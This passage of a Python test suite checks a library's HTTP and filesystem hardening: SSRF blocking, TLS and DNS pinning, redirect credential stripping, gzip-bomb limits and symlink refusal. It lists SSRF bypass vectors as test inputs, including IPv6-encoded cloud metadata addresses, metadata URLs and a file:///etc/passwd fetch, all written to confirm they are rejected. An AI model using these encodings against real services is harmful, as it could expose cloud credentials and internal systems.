"""Tests for SSRF/IPv4/IPv6/TLS/DNS-pinning, HTTP pooling, gzip bounds, symlinks, redaction, ReDoS, and linting."""

from __future__ import annotations

import contextlib
import gc
import gzip
import http.client
import io
import ipaddress
import json
import os
import socket
import ssl
import time
import unittest
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any
from unittest import mock

from _helpers import (
    FastHTTPRequestHandler,
    _can_create_symlink,
    _HermeticTestCase,
    _start_server,
    mm,
)


class SsrfTlsAndHttpSecurityTests(_HermeticTestCase):
    def test_ssrf_all_ipv4_ipv6_transition_zone_userinfo_and_metadata_blocked(self) -> None:
        from metamorph_lib import io_utils

        # IPv4 & IPv6 transition bypass vectors blocked under block_private=True.
        private_vectors = [
            "http://100.100.100.200/latest/meta-data/",  # Alibaba IMDS
            "http://100.64.0.1/internal",  # CGNAT RFC 6598
            "http://100.127.255.254/internal",  # CGNAT upper bound
            "http://[2002:a9fe:a9fe::1]/",  # 6to4 -> 169.254.169.254
            "http://[2002:7f00:0001::1]/",  # 6to4 -> 127.0.0.1
            "http://[2002:0a00:0001::1]/",  # 6to4 -> 10.0.0.1
            "http://[2001:0000:4136:e378:8000:63bf:3fff:fdd2]/",  # Teredo
            "http://[64:ff9b::169.254.169.254]/",  # NAT64 well-known -> IMDS
            "http://[64:ff9b::10.0.0.1]/",  # NAT64 well-known -> RFC1918
            "http://[64:ff9b:1::127.0.0.1]/",  # NAT64 local-use -> loopback
            "http://[::169.254.169.254]/",  # IPv4-compatible -> IMDS
            "http://[::10.0.0.1]/",  # IPv4-compatible -> RFC1918
            "http://[fd00:ec2::254]/",  # AWS IPv6 IMDS
            "http://[fd00:ec2::254%25eth0]/",  # Scoped IPv6 percent-encoded zone
            "http://[fe80::1%25eth0]/",  # Scoped link-local IPv6
        ]
        for url in private_vectors:
            with self.subTest(private_url=url), self.assertRaises(mm.HttpSecurityError):
                mm.validate_http_url(url, block_private=True, block_metadata=True)

        # Metadata vectors blocked EVEN when block_private=False!
        metadata_vectors = [
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.170.2/v2/credentials",
            "http://100.100.100.200/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://[2002:a9fe:a9fe::1]/",
            "http://[64:ff9b::169.254.169.254]/",
            "http://[::169.254.169.254]/",
            "http://[fd00:ec2::254]/",
            "http://[fd00:ec2::254%25eth0]/",
            "http://[2001:0000:a9fe:a9fe:8000:63bf:5601:5601]/",  # Teredo embedding 169.254.169.254
        ]
        for url in metadata_vectors:
            with self.subTest(metadata_url=url), self.assertRaises(mm.HttpSecurityError):
                mm.validate_http_url(url, block_private=False, block_metadata=True)

        # Scoped raw %zone string and invalid scoped non-IP hostname rejected.
        with self.assertRaises(mm.HttpSecurityError):
            io_utils._check_host_ips("fd00:ec2::254%eth0", block_private=False, block_metadata=True)
        with self.assertRaises(mm.HttpSecurityError):
            io_utils._check_host_ips("not:an:ip%eth0", block_private=False, block_metadata=True)
        with self.assertRaises(mm.HttpSecurityError):
            io_utils._resolve_and_validate_ips(
                "not:an:ip%eth0", None, block_private=False, block_metadata=True
            )

        # URL embedded userinfo rejected.
        for userinfo_url in (
            "https://user:pass@example.com/api",
            "https://token@example.com/api",
        ):
            with self.subTest(url=userinfo_url), self.assertRaises(mm.HttpSecurityError):
                mm.validate_http_url(userinfo_url, resolve_dns=False)

        # _is_loopback_host handles IPv4-mapped IPv6, ::1, and trailing dot localhost.
        self.assertTrue(io_utils._is_loopback_host("::ffff:127.0.0.1"))
        self.assertTrue(io_utils._is_loopback_host("::1"))
        self.assertTrue(io_utils._is_loopback_host("localhost."))
        self.assertFalse(io_utils._is_loopback_host("93.184.216.34"))

        # Plaintext credentials blocked on non-loopback (cookie, proxy-authorization, authorization).
        with self.assertRaises(mm.HttpSecurityError):
            mm.http_request("http://93.184.216.34/a", headers={"Cookie": "sid=1"})
        with self.assertRaises(mm.HttpSecurityError):
            mm.http_request("http://93.184.216.34/a", headers={"Proxy-Authorization": "Basic x"})
        with mock.patch.dict(os.environ, {"METAMORPH_ALLOW_INSECURE_HTTP": "1"}):
            mm.validate_http_url(
                "http://93.184.216.34/a", has_credentials=True, resolve_dns=False
            )

        # Fail-closed DNS errors and empty address lists.
        with (
            mock.patch("socket.getaddrinfo", side_effect=OSError("nxdomain")),
            self.assertRaises(mm.HttpSecurityError),
        ):
            io_utils._resolve_and_validate_ips(
                "nx.invalid", 80, block_private=True, block_metadata=True
            )
        with (
            mock.patch("socket.getaddrinfo", return_value=[]),
            self.assertRaises(mm.HttpSecurityError),
        ):
            io_utils._resolve_and_validate_ips(
                "empty.invalid", 80, block_private=True, block_metadata=True
            )

    def test_tls12_context_no_env_proxy_and_dns_pinning(self) -> None:
        from metamorph_lib import io_utils

        # TLS context enforces CERT_REQUIRED, check_hostname, TLS 1.2+.
        ctx = io_utils._make_ssl_context()
        self.assertTrue(ctx.check_hostname)
        self.assertEqual(ctx.verify_mode, ssl.CERT_REQUIRED)
        self.assertEqual(ctx.minimum_version, ssl.TLSVersion.TLSv1_2)

        # OpenerDirector explicitly excludes FileHandler/FTPHandler/DataHandler and registers no active ProxyHandler.
        opener = io_utils._build_safe_opener(
            allow_redirects=True,
            origin_is_public=False,
            block_private=False,
            block_metadata=True,
        )
        handler_names = {type(h).__name__ for h in opener.handlers}
        self.assertNotIn("ProxyHandler", handler_names)
        self.assertNotIn("FileHandler", handler_names)
        self.assertNotIn("FTPHandler", handler_names)
        self.assertNotIn("DataHandler", handler_names)

        # Hostile HTTP_PROXY env var is ignored completely by http_request.
        class OkHandler(FastHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self) -> None:
                raw = b'{"ok":true}'
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)

        srv, _ = _start_server(OkHandler)
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        port = srv.server_address[1]

        with mock.patch.dict(
            os.environ,
            {"HTTP_PROXY": "http://127.0.0.1:1", "HTTPS_PROXY": "http://127.0.0.1:1"},
        ):
            status, _, _, body = mm.http_request(f"http://127.0.0.1:{port}/ping")
        self.assertEqual(status, 200)
        self.assertEqual(body, b'{"ok":true}')

        # DNS-pinned OriginHttpPool resolves hostname ONCE across multiple requests (zero re-resolution).
        with (
            mock.patch(
                "socket.getaddrinfo",
                return_value=[(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", port))],
            ) as m_dns,
            io_utils.OriginHttpPool(timeout=5.0) as pool,
        ):
            for _ in range(5):
                st, _, _, b = pool.request(f"http://pinned-local.test:{port}/ping")
                self.assertEqual(st, 200)
                self.assertEqual(b, b'{"ok":true}')
        self.assertEqual(m_dns.call_count, 1)

        # HTTPS checkout constructs PinnedHTTPSConnection with hardened SSL context.
        with io_utils.OriginHttpPool(timeout=5.0) as pool:
            conn = pool._checkout("https", "example.com", 443, 5.0)
            self.assertEqual(type(conn).__name__, "PinnedHTTPSConnection")
            self.assertEqual(conn._pinned_ssl_ctx.minimum_version, ssl.TLSVersion.TLSv1_2)
            # Exercise PinnedHTTPSConnection._get_endpoints() + connect() wrap & error rollback.
            fake_raw = mock.Mock()
            fake_tls = mock.Mock()
            with (
                mock.patch("metamorph_lib.io_utils._resolve_and_validate_ips", return_value=([(socket.AF_INET, "93.184.216.34")], True)),
                mock.patch("metamorph_lib.io_utils._connect_pinned_socket", return_value=fake_raw),
                mock.patch.object(conn._pinned_ssl_ctx, "wrap_socket", return_value=fake_tls),
            ):
                conn.connect()
                self.assertIs(conn.sock, fake_tls)
            # TLS wrap failure closes raw socket and re-raises.
            fake_raw2 = mock.Mock()
            with (
                mock.patch("metamorph_lib.io_utils._resolve_and_validate_ips", return_value=([(socket.AF_INET, "93.184.216.34")], True)),
                mock.patch("metamorph_lib.io_utils._connect_pinned_socket", return_value=fake_raw2),
                mock.patch.object(conn._pinned_ssl_ctx, "wrap_socket", side_effect=ssl.SSLError("bad cert")),
                self.assertRaises(ssl.SSLError),
            ):
                conn.connect()
            fake_raw2.close.assert_called_once()
            conn.close()

        # DNS cache without lock + eviction when cache reaches _DNS_CACHE_MAX.
        dns_cache: dict[tuple[str, int], tuple[float, list[tuple[int, str]]]] = {
            (f"h{i}.example", 80): (time.monotonic() + 60.0, [(socket.AF_INET, "93.184.216.34")])
            for i in range(io_utils._DNS_CACHE_MAX)
        }
        with mock.patch(
            "socket.getaddrinfo", return_value=[(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 80))]
        ) as m_dns2:
            eps1, _ = io_utils._resolve_and_validate_ips(
                "fresh.example", 80, block_private=True, block_metadata=True, dns_cache=dns_cache
            )
            eps2, _ = io_utils._resolve_and_validate_ips(
                "fresh.example", 80, block_private=True, block_metadata=True, dns_cache=dns_cache
            )
        self.assertEqual(eps1, eps2)
        self.assertEqual(m_dns2.call_count, 1)
        self.assertEqual(len(dns_cache), 1)

    def test_cross_origin_redirect_strips_credentials_and_blocks_307_body(self) -> None:
        from metamorph_lib import io_utils

        received_headers: list[dict[str, str]] = []
        received_methods: list[str] = []

        class TargetHandler(FastHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self) -> None:
                received_methods.append("GET")
                received_headers.append({k.lower(): v for k, v in self.headers.items()})
                body = b'{"ok": true}'
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_POST(self) -> None:
                received_methods.append("POST")
                received_headers.append({k.lower(): v for k, v in self.headers.items()})
                self.send_response(200)
                self.send_header("Content-Length", "2")
                self.end_headers()
                self.wfile.write(b"ok")

        target_srv, _ = _start_server(TargetHandler)
        target_port = target_srv.server_address[1]
        self.addCleanup(target_srv.server_close)
        self.addCleanup(target_srv.shutdown)

        class RedirectHandler(FastHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self) -> None:
                if self.path == "/loop":
                    self.send_response(302)
                    self.send_header("Location", "/loop")
                    self.send_header("Content-Length", "0")
                    self.end_headers()
                    return
                self.send_response(302)
                self.send_header("Location", f"http://127.0.0.1:{target_port}/dest")
                self.send_header("Content-Length", "0")
                self.end_headers()

            def do_POST(self) -> None:
                clen = int(self.headers.get("Content-Length", "0"))
                if clen:
                    self.rfile.read(clen)
                code = 307 if self.path == "/307" else 302
                self.send_response(code)
                self.send_header("Location", f"http://127.0.0.1:{target_port}/dest")
                self.send_header("Content-Length", "0")
                self.end_headers()

        redir_srv, _ = _start_server(RedirectHandler)
        redir_port = redir_srv.server_address[1]
        self.addCleanup(redir_srv.server_close)
        self.addCleanup(redir_srv.shutdown)

        creds = {"Authorization": "Bearer secret-tok", "x-api-key": "secret-key"}
        status, final_url, _, _ = mm.http_request(
            f"http://127.0.0.1:{redir_port}/start", headers=creds
        )
        self.assertEqual(status, 200)
        self.assertIn(f":{target_port}/dest", final_url)
        self.assertNotIn("authorization", received_headers[-1])
        self.assertNotIn("x-api-key", received_headers[-1])

        with io_utils.OriginHttpPool(timeout=10.0) as pool:
            p_status, _, _, _ = pool.request(
                f"http://127.0.0.1:{redir_port}/start", headers=creds
            )
            self.assertEqual(p_status, 200)
            self.assertNotIn("authorization", received_headers[-1])

            # 302 POST -> GET downgrade strips Content-Type / Content-Length.
            p_post, _, _, _ = pool.request(
                f"http://127.0.0.1:{redir_port}/302",
                method="POST",
                headers={"Content-Type": "application/json"},
                data=b'{"x":1}',
            )
            self.assertEqual(p_post, 200)
            self.assertEqual(received_methods[-1], "GET")
            self.assertNotIn("content-type", received_headers[-1])

            # Cross-origin 307 with request body raises HttpSecurityError.
            with self.assertRaises(mm.HttpSecurityError):
                pool.request(
                    f"http://127.0.0.1:{redir_port}/307",
                    method="POST",
                    data=b"sensitive-body",
                )

        # allow_redirects=False returns 302 directly without following.
        with io_utils.OriginHttpPool(timeout=5.0, allow_redirects=False) as no_redir_pool:
            st_nr, _, hdrs_nr, _ = no_redir_pool.request(f"http://127.0.0.1:{redir_port}/start")
            self.assertEqual(st_nr, 302)
            self.assertIn("location", hdrs_nr)

        # max_redirects cap raises HttpSecurityError.
        with (
            io_utils.OriginHttpPool(timeout=5.0, max_redirects=2) as cap_pool,
            self.assertRaises(mm.HttpSecurityError),
        ):
            cap_pool.request(f"http://127.0.0.1:{redir_port}/loop")

    def test_pool_stale_keepalive_retry_and_idle_ttl_eviction(self) -> None:
        from metamorph_lib import io_utils

        call_count = 0

        class StaleThenOkHandler(FastHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self) -> None:
                nonlocal call_count
                call_count += 1
                raw = b"fresh-ok"
                self.send_response(200)
                self.send_header("Content-Length", str(len(raw)))
                self.send_header("Connection", "keep-alive")
                self.end_headers()
                self.wfile.write(raw)

        srv, _ = _start_server(StaleThenOkHandler)
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        base = f"http://127.0.0.1:{srv.server_address[1]}"

        class _DeadKeepAliveConn:
            timeout = 5.0
            sock = None
            closed = False

            def request(self, *args: Any, **kwargs: Any) -> None:
                raise http.client.RemoteDisconnected("peer closed idle socket")

            def close(self) -> None:
                self.closed = True

        with io_utils.OriginHttpPool(timeout=5.0) as pool:
            dead = _DeadKeepAliveConn()
            pool._checkin("http", "127.0.0.1", srv.server_address[1], dead)
            st, _, _, body = pool.request(f"{base}/retry")
            self.assertEqual(st, 200)
            self.assertEqual(body, b"fresh-ok")
            self.assertTrue(dead.closed)

            # Expired idle connection is evicted and closed during _checkout.
            old_conn = _DeadKeepAliveConn()
            pool._checkin("http", "127.0.0.1", srv.server_address[1], old_conn)
            pool._idle_ts[id(old_conn)] = time.monotonic() - 120.0
            fresh_conn = pool._checkout("http", "127.0.0.1", srv.server_address[1], 5.0)
            self.assertIsNot(fresh_conn, old_conn)
            self.assertTrue(old_conn.closed)
            fresh_conn.close()

    def test_file_scheme_metadata_and_plaintext_creds_blocked(self) -> None:
        tmp = self.make_tmp_dir()
        code_f, _, err_f = self.run_cli_exit(["fetch", "file:///etc/passwd", "--out", str(tmp / "q")])
        self.assertEqual(code_f, 2)
        self.assertIn("scheme", err_f.lower())

        tf = mm.trap_fetch("file:///etc/passwd")
        self.assertEqual(tf["status"], 0)
        self.assertIn("scheme", tf.get("error", "").lower())

        with self.assertRaises(RuntimeError):
            mm.github_json("/repos/o/r/commits", api_url="file:///etc")
        with self.assertRaises(mm.ProviderError):
            mm.resolve_provider("openai", "file:///etc", "m")

        with self.assertRaises(mm.HttpSecurityError):
            mm.validate_http_url("http://api.example.com/v1", has_credentials=True)

        err_buf = io.StringIO()
        with contextlib.redirect_stderr(err_buf), self.assertRaises(mm.ProviderError):
            mm.resolve_provider("openai", "http://api.example.com/v1", "m", api_key="k")
        self.assertIn("deprecated", err_buf.getvalue())

        key_file = tmp / "key.txt"
        key_file.write_text("file-secret-value\n", encoding="utf-8")
        if os.name == "posix":
            os.chmod(key_file, 0o600)
        cfg = mm.resolve_provider(
            "openai", "https://api.example.com/v1", "m", api_key_file=str(key_file)
        )
        self.assertEqual(cfg["api_key"], "file-secret-value")

    def test_redirect_security_private_vs_public_and_metadata(self) -> None:
        from metamorph_lib import io_utils

        self.assertFalse(io_utils._is_public_host("10.0.0.5"))
        self.assertFalse(io_utils._is_public_host("192.168.1.20"))
        self.assertFalse(io_utils._is_public_host("127.0.0.1"))
        self.assertFalse(io_utils._is_public_host("::ffff:10.0.0.5"))
        self.assertTrue(io_utils._is_public_host("93.184.216.34"))
        self.assertTrue(io_utils._is_public_host(""))
        with mock.patch("socket.getaddrinfo", return_value=[(socket.AF_INET, 1, 6, "", ("10.1.2.3", 0))]):
            self.assertFalse(io_utils._is_public_host("lan.internal"))
        with mock.patch("socket.getaddrinfo", return_value=[(socket.AF_INET, 1, 6, "", ("93.184.216.34", 0))]):
            self.assertTrue(io_utils._is_public_host("public.example"))
        with mock.patch("socket.getaddrinfo", side_effect=OSError("dns failed")):
            self.assertTrue(io_utils._is_public_host("unknown.example"))

        mapped_meta = ipaddress.ip_address("::ffff:169.254.169.254")
        self.assertTrue(io_utils._is_metadata_or_link_local_ip(mapped_meta))
        self.assertTrue(io_utils._is_private_or_internal_ip(mapped_meta))

        empty_fp = io.BytesIO()
        empty_hdrs = http.client.HTTPMessage()
        # Reuse one SSL context across the 4 http:// redirect openers (real TLS context tested separately).
        light_ssl = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        with mock.patch.object(io_utils, "_make_ssl_context", return_value=light_ssl):
            priv_opener = io_utils._build_safe_opener(
                allow_redirects=True,
                origin_is_public=io_utils._is_public_host("10.0.0.5"),
                block_private=False,
                block_metadata=True,
            )
            pub_opener = io_utils._build_safe_opener(
                allow_redirects=True,
                origin_is_public=io_utils._is_public_host("93.184.216.34"),
                block_private=False,
                block_metadata=True,
            )
            no_redir = io_utils._build_safe_opener(
                allow_redirects=False,
                origin_is_public=False,
                block_private=False,
                block_metadata=True,
            )
            cap_opener = io_utils._build_safe_opener(
                allow_redirects=True,
                origin_is_public=False,
                block_private=False,
                block_metadata=True,
                max_redirects=1,
            )
        priv_handler = next(
            h for h in priv_opener.handlers if isinstance(h, urllib.request.HTTPRedirectHandler)
        )
        req_priv = urllib.request.Request("http://10.0.0.5/login")
        new_req = priv_handler.redirect_request(
            req_priv, empty_fp, 302, "Found", empty_hdrs, "http://10.0.0.5/dashboard"
        )
        self.assertIsNotNone(new_req)
        assert new_req is not None
        self.assertEqual(new_req.full_url, "http://10.0.0.5/dashboard")

        # Cross-origin 307 with body rejected in SafeRedirectHandler too.
        req_post = urllib.request.Request("http://10.0.0.5/api", data=b"body", method="POST")
        with self.assertRaises(mm.HttpSecurityError):
            priv_handler.redirect_request(
                req_post, empty_fp, 307, "Temporary Redirect", empty_hdrs, "http://10.0.0.6/api"
            )

        for meta_dest in (
            "http://169.254.169.254/latest/meta-data/",
            "http://[::ffff:169.254.169.254]/latest/meta-data/",
        ):
            with self.subTest(meta_dest=meta_dest), self.assertRaises(mm.HttpSecurityError):
                priv_handler.redirect_request(
                    req_priv, empty_fp, 302, "Found", empty_hdrs, meta_dest
                )

        pub_handler = next(
            h for h in pub_opener.handlers if isinstance(h, urllib.request.HTTPRedirectHandler)
        )
        req_pub = urllib.request.Request("http://93.184.216.34/start")
        for blocked_dest in (
            "http://10.0.0.1/admin",
            "http://127.0.0.1/internal",
            "http://192.168.1.1/router",
            "http://169.254.169.254/latest/meta-data/",
            "http://[::ffff:169.254.169.254]/latest/meta-data/",
        ):
            with self.subTest(blocked_dest=blocked_dest), self.assertRaises(mm.HttpSecurityError):
                pub_handler.redirect_request(
                    req_pub, empty_fp, 302, "Found", empty_hdrs, blocked_dest
                )

        with (
            mock.patch(
                "socket.getaddrinfo", return_value=[(socket.AF_INET, 1, 6, "", ("169.254.169.254", 0))]
            ),
            self.assertRaises(mm.HttpSecurityError),
        ):
            mm.validate_http_url("http://rebind.example/", block_private=False, block_metadata=True)
        with (
            mock.patch("socket.getaddrinfo", return_value=[(socket.AF_INET, 1, 6, "", ("10.0.0.2", 0))]),
            self.assertRaises(mm.HttpSecurityError),
        ):
            mm.validate_http_url("http://corp.example/", block_private=True)

        nr_handler = next(
            h for h in no_redir.handlers if isinstance(h, urllib.request.HTTPRedirectHandler)
        )
        with self.assertRaises(urllib.error.HTTPError):
            nr_handler.redirect_request(
                req_priv, empty_fp, 302, "Found", empty_hdrs, "http://10.0.0.5/next"
            )

        cap_handler = next(
            h for h in cap_opener.handlers if isinstance(h, urllib.request.HTTPRedirectHandler)
        )
        self.assertIsNotNone(
            cap_handler.redirect_request(
                req_priv, empty_fp, 302, "Found", empty_hdrs, "http://10.0.0.5/hop1"
            )
        )
        with self.assertRaises(mm.HttpSecurityError):
            cap_handler.redirect_request(
                req_priv, empty_fp, 302, "Found", empty_hdrs, "http://10.0.0.5/hop2"
            )

        for bad_url in ("", "   ", "http://bad host/x", "http://bad\n.example/", "http:///nohost"):
            with self.subTest(bad_url=bad_url), self.assertRaises(mm.HttpSecurityError):
                mm.validate_http_url(bad_url)

    def test_read_stream_bounded_gzip_exact_overflow_bomb_and_error_body(self) -> None:
        from metamorph_lib import io_utils

        payload100 = b"A" * 100
        gz100 = gzip.compress(payload100)

        for csz in (65536, 16, 4):
            with self.subTest(chunk_size=csz):
                body, trunc = io_utils._read_stream_bounded(
                    io.BytesIO(gz100),
                    max_bytes=100,
                    content_encoding="gzip",
                    chunk_size=csz,
                )
                self.assertEqual(body, payload100)
                self.assertFalse(trunc)

        for csz in (65536, 16, 4):
            with self.subTest(overflow_chunk_size=csz):
                with self.assertRaises(mm.ResponseTooLargeError):
                    io_utils._read_stream_bounded(
                        io.BytesIO(gz100),
                        max_bytes=99,
                        content_encoding="gzip",
                        chunk_size=csz,
                    )
                t_body, was_trunc = io_utils._read_stream_bounded(
                    io.BytesIO(gz100),
                    max_bytes=99,
                    content_encoding="gzip",
                    truncate=True,
                    chunk_size=csz,
                )
                self.assertEqual(t_body, b"A" * 99)
                self.assertTrue(was_trunc)

        # Single gzip stream with multi-block payload hitting exact boundary at remaining == 0.
        gz_exact_plus = gzip.compress(bytes((i * 37) & 0xFF for i in range(1200)))
        with self.assertRaises(mm.ResponseTooLargeError):
            io_utils._read_stream_bounded(
                io.BytesIO(gz_exact_plus), max_bytes=500, content_encoding="gzip", chunk_size=16
            )
        t_two, f_two = io_utils._read_stream_bounded(
            io.BytesIO(gz_exact_plus), max_bytes=500, content_encoding="gzip", truncate=True, chunk_size=16
        )
        self.assertEqual(len(t_two), 500)
        self.assertTrue(f_two)

        bomb = gzip.compress(b"\x00" * (512 * 1024))
        with self.assertRaises(mm.ResponseTooLargeError):
            io_utils._read_stream_bounded(
                io.BytesIO(bomb), max_bytes=1024, content_encoding="gzip"
            )
        b_trunc, b_flag = io_utils._read_stream_bounded(
            io.BytesIO(bomb), max_bytes=1024, content_encoding="gzip", truncate=True
        )
        self.assertEqual(len(b_trunc), 1024)
        self.assertTrue(b_flag)

        with self.assertRaises(ValueError):
            io_utils._read_stream_bounded(
                io.BytesIO(b"\x1f\x8b\x08\x00corrupt-gzip-payload"),
                max_bytes=1024,
                content_encoding="gzip",
            )

        p_ok, p_trunc = io_utils._read_stream_bounded(io.BytesIO(payload100), max_bytes=100)
        self.assertEqual(p_ok, payload100)
        self.assertFalse(p_trunc)
        with self.assertRaises(mm.ResponseTooLargeError):
            io_utils._read_stream_bounded(io.BytesIO(payload100), max_bytes=99)
        p_cut, p_cut_flag = io_utils._read_stream_bounded(
            io.BytesIO(payload100), max_bytes=99, truncate=True
        )
        self.assertEqual(len(p_cut), 99)
        self.assertTrue(p_cut_flag)

        # read_http_error_body decodes gzipped & plain HTTPError bodies and survives corrupt/OSError.
        hdrs_gz = http.client.HTTPMessage()
        hdrs_gz["Content-Encoding"] = "gzip"
        err_gz = urllib.error.HTTPError(
            "https://example.org/err", 500, "Err", hdrs_gz, io.BytesIO(gzip.compress(b"gzip-err-msg"))
        )
        self.assertEqual(io_utils.read_http_error_body(err_gz), b"gzip-err-msg")
        err_bad_gz = urllib.error.HTTPError(
            "https://example.org/err", 500, "Err", hdrs_gz, io.BytesIO(b"\x1f\x8bcorrupt")
        )
        self.assertEqual(io_utils.read_http_error_body(err_bad_gz), b"")
        err_plain = urllib.error.HTTPError(
            "https://example.org/err", 400, "Bad", http.client.HTTPMessage(), io.BytesIO(b"plain-err")
        )
        self.assertEqual(io_utils.read_http_error_body(err_plain), b"plain-err")
        broken_fp = mock.Mock()
        broken_fp.read.side_effect = OSError("closed")
        err_os = urllib.error.HTTPError(
            "https://example.org/err", 500, "Err", http.client.HTTPMessage(), broken_fp
        )
        self.assertEqual(io_utils.read_http_error_body(err_os), b"")

        # Exercise remaining <= 0 gzip unconsumed_tail & extra-raw-tail paths (non-truncate + truncate).
        raw_many = bytes((i * 19 + 7) & 0xFF for i in range(400))
        gz_many = gzip.compress(raw_many)
        for cap in (1, 10, 64):
            with self.assertRaises(mm.ResponseTooLargeError):
                io_utils._read_stream_bounded(
                    io.BytesIO(gz_many), max_bytes=cap, content_encoding="gzip", chunk_size=8
                )
            b_out, b_fl = io_utils._read_stream_bounded(
                io.BytesIO(gz_many), max_bytes=cap, content_encoding="gzip", truncate=True, chunk_size=8
            )
            self.assertEqual(b_out, raw_many[:cap])
            self.assertTrue(b_fl)
        # Exact gzip match with trailing unused bytes triggers extra-raw-cap loop cleanly.
        gz_exact = gzip.compress(b"Z" * 32)
        ok_b, ok_tr = io_utils._read_stream_bounded(
            io.BytesIO(gz_exact), max_bytes=32, content_encoding="gzip", chunk_size=4
        )
        self.assertEqual(ok_b, b"Z" * 32)
        self.assertFalse(ok_tr)
        # Truncate mode on exact gzip stream (remaining==0, probes 1 byte of gzip trailer).
        ok_bt, ok_trt = io_utils._read_stream_bounded(
            io.BytesIO(gz_exact), max_bytes=32, content_encoding="gzip", truncate=True, chunk_size=4
        )
        self.assertEqual(ok_bt, b"Z" * 32)
        self.assertFalse(ok_trt)


class FilesystemRedactionAndRedosTests(_HermeticTestCase):
    _disable_fsync = False

    def test_weak_locks_atomic_rollback_jsonl_reverse_walk_and_redaction(self) -> None:
        from metamorph_lib import io_utils

        self.assertFalse(hasattr(io_utils.DossierContext, "invalidate"))
        key = f"weak-lock-test-{os.getpid()}-{time.time_ns()}"
        lock_obj = io_utils._thread_lock_for(key)
        self.assertIn(key, io_utils._PATH_LOCKS)
        with lock_obj:
            self.assertIs(io_utils._thread_lock_for(key), lock_obj)
        del lock_obj
        gc.collect()
        self.assertNotIn(key, io_utils._PATH_LOCKS)

        tmp = self.make_tmp_dir()
        # atomic_write_bytes unlinks tmp file cleanly if os.replace fails.
        with (
            mock.patch("os.replace", side_effect=OSError("disk full")),
            self.assertRaises(OSError),
        ):
            io_utils.atomic_write_bytes(tmp / "fail.bin", b"data")
        self.assertEqual(list(tmp.glob("*.tmp")), [])

        # Private permissions on POSIX.
        priv_dir = io_utils.ensure_private_dir(tmp / "priv")
        priv_file = priv_dir / "secret.json"
        io_utils.atomic_write_json(priv_file, {"k": 1}, mode=0o600)
        if os.name == "posix":
            self.assertEqual(priv_dir.stat().st_mode & 0o777, 0o700)
            self.assertEqual(priv_file.stat().st_mode & 0o777, 0o600)

        # load_json_strict & multi-block reverse-EOF read_jsonl_rows (>16 KiB).
        with self.assertRaises(ValueError):
            io_utils.load_json_strict(tmp / "absent.json")
        arr_file = tmp / "arr.json"
        arr_file.write_text("[1, 2, 3]\n", encoding="utf-8")
        with self.assertRaises(ValueError):
            io_utils.load_json_strict(arr_file)

        jl = tmp / "rows.jsonl"
        lines = ['\n', '{bad json\n', '[1,2]\n']
        lines.extend(
            f'{{"kind":"note","idx":{i},"text":"payload-{"x" * 120}-{i}"}}\n' for i in range(180)
        )
        lines.append('{"kind":"dead-end","idx":999,"text":"final-match"}\n')
        jl.write_text("".join(lines), encoding="utf-8")
        self.assertEqual(len(io_utils.read_jsonl_rows(jl, kind="note")), 180)
        tail3 = io_utils.read_jsonl_rows(jl, limit=3)
        self.assertEqual([r["idx"] for r in tail3], [178, 179, 999])
        self.assertEqual(io_utils.read_jsonl_rows(jl, query="final-match", limit=5)[0]["idx"], 999)

        data, truncated = io_utils.read_bounded_bytes(jl, 8)
        self.assertEqual(len(data), 8)
        self.assertTrue(truncated)
        if _can_create_symlink():
            sym = tmp / "jl_sym.jsonl"
            os.symlink(jl, sym)
            with self.assertRaises(OSError):
                io_utils.read_bounded_bytes(sym, 8)

        # _json_contains covers nested lists, numbers, keys, and JSON fallback.
        self.assertTrue(io_utils._json_contains({"tags": ["alpha", 42]}, "42"))
        self.assertTrue(io_utils._json_contains({"specialKey": None}, "specialkey"))
        self.assertFalse(io_utils._json_contains({"a": [1, 2]}, "absent-needle"))

        # load_json_strict fails cleanly on missing, directory OSError, corrupt JSON, and non-dict.
        with self.assertRaises(ValueError):
            io_utils.load_json_strict(tmp / "missing.json", "test")
        with self.assertRaises(ValueError):
            io_utils.load_json_strict(tmp, "dir-as-json")
        bad_json = tmp / "bad.json"
        bad_json.write_text("{broken", encoding="utf-8")
        with self.assertRaises(ValueError):
            io_utils.load_json_strict(bad_json, "corrupt")
        arr_json = tmp / "arr.json"
        arr_json.write_text("[1, 2]", encoding="utf-8")
        with self.assertRaises(ValueError):
            io_utils.load_json_strict(arr_json, "array")

        # read_jsonl_rows reverse-block tailing (>8KB), prefilter misses, bad lines, limit<=0, OSError.
        jlog = tmp / "big.jsonl"
        filler = "x" * 200
        jlines = [
            json.dumps({"kind": "note", "text": f"first-{filler}"}),
            "",
            "not-valid-json",
            "[1, 2, 3]",
        ] + [
            json.dumps({"kind": "other" if i % 2 else "note", "text": f"row-{i}-{filler}"})
            for i in range(60)
        ]
        jlog.write_text("\n".join(jlines) + "\n", encoding="utf-8")
        self.assertEqual(io_utils.read_jsonl_rows(jlog, limit=0), [])
        tail = io_utils.read_jsonl_rows(jlog, kind="note", query="row-5", limit=2)
        self.assertEqual(len(tail), 2)
        self.assertIn("row-5", tail[-1]["text"])
        all_rows = io_utils.read_jsonl_rows(jlog, query="first-")
        self.assertEqual(len(all_rows), 1)
        self.assertEqual(io_utils.read_jsonl_rows(tmp), [])

        # walk_files exts & max_size filtering.
        wf_dir = tmp / "wf"
        wf_dir.mkdir()
        (wf_dir / "small.py").write_text("x = 1\n", encoding="utf-8")
        (wf_dir / "big.py").write_text("x" * 200, encoding="utf-8")
        (wf_dir / "ignore.txt").write_text("hi\n", encoding="utf-8")
        walked = [
            p.name
            for p in io_utils.walk_files(wf_dir, exts=frozenset({".py"}), max_size=50)
        ]
